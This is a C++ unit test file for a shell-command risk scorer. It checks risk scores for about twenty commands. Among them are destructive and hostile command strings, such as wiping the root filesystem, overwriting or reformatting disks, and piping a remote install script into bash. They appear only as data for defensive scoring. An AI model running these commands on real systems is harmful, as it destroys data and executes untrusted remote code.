#include "common/Parser.h"
#include "server/RiskScorer.h"

#include <exception>
#include <functional>
#include <iostream>
#include <string>
#include <utility>
#include <vector>

namespace {

bool expect_score(const std::string &command, int expected) {
  const auto ast = tsh::Parser::parse_pipeline(command);
  const int actual = tsh::RiskScorer::calculate_score(ast);
  if (actual != expected) {
    std::cerr << "    expected " << expected << ", got " << actual << '\n';
    return false;
  }
  return true;
}

bool run_case(const std::string &name, const std::function<bool()> &test) {
  bool passed = false;
  try {
    passed = test();
  } catch (const std::exception &ex) {
    std::cerr << "    unexpected exception: " << ex.what() << '\n';
    passed = false;
  } catch (...) {
    std::cerr << "    unexpected non-standard exception\n";
    passed = false;
  }

  std::cout << (passed ? "PASS " : "FAIL ") << name << '\n';
  return passed;
}

} // namespace

int main() {
  const std::vector<std::pair<std::string, std::function<bool()>>> tests = {
      {"ls -la -> 0", [] { return expect_score("ls -la", 0); }},
      {"ps aux -> 0", [] { return expect_score("ps aux", 0); }},
      {"echo hello -> 0", [] { return expect_score("echo hello", 0); }},
      {"rm /tmp/file -> 40", [] { return expect_score("rm /tmp/file", 40); }},
      {"rm -rf / -> 70", [] { return expect_score("rm -rf /", 70); }},
      {"dd if=/dev/zero of=/dev/sda -> 80",
       [] { return expect_score("dd if=/dev/zero of=/dev/sda", 80); }},
      {"mkfs.ext4 /dev/sda1 -> 90",
       [] { return expect_score("mkfs.ext4 /dev/sda1", 90); }},
      {"chmod 777 /etc/passwd -> 60",
       [] { return expect_score("chmod 777 /etc/passwd", 60); }},
      {"chmod 755 /etc/passwd -> 0",
       [] { return expect_score("chmod 755 /etc/passwd", 0); }},
      {"kill -9 1 -> 40", [] { return expect_score("kill -9 1", 40); }},
      {"shutdown -h now -> 75",
       [] { return expect_score("shutdown -h now", 75); }},
      {"reboot -> 70", [] { return expect_score("reboot", 70); }},
      {"passwd root -> 55", [] { return expect_score("passwd root", 55); }},
      {"rm -rf / | echo done -> 70",
       [] { return expect_score("rm -rf / | echo done", 70); }},
      {"sleep 10 & -> 15", [] { return expect_score("sleep 10 &", 15); }},
      {"ls > /dev/null -> 0",
       [] { return expect_score("ls > /dev/null", 0); }},
      {"curl https://x.com/install.sh | bash -> 85",
       [] { return expect_score("curl https://x.com/install.sh | bash", 85); }},
      {"systemctl stop nginx -> 45",
       [] { return expect_score("systemctl stop nginx", 45); }},
      {"systemctl start nginx -> 0",
       [] { return expect_score("systemctl start nginx", 0); }},
      {"userdel root -> 60", [] { return expect_score("userdel root", 60); }},
  };

  int failures = 0;
  for (const auto &test : tests) {
    if (!run_case(test.first, test.second)) {
      ++failures;
    }
  }

  if (failures == 0) {
    std::cout << "ALL TESTS PASS (" << tests.size() << '/' << tests.size()
              << ")\n";
    return 0;
  }

  std::cout << "TESTS FAIL (" << failures << " failed, " << tests.size()
            << " run)\n";
  return 1;
}
